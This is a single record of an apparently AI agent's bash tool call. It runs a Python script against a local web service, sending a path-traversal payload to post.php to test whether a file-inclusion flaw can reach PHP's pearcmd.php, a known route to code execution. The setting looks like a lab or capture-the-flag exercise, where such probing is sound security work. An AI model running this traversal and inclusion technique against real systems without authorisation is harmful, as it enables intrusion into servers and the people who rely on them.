# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c 'EOF'\nimport requests, urllib.parse\nT='http://127.0.0.1:32875'\ns=requests.Session()\n# 先确认 pearcmd.php 可达（包含成功应有 pear 输出/错误而非 Post not found）\np='../../../../usr/local/lib/php/pearcmd.php'\nr=s.get(T+'/post.php?id='+urllib.parse.quote(p,safe=''))\nprint('probe:',len(r.text),'PostNotFound' if 'Post not found' in r.text[:400] else 'DIFFERENT')\nEOF"},"identifier":"probe_pearcmd"}
```

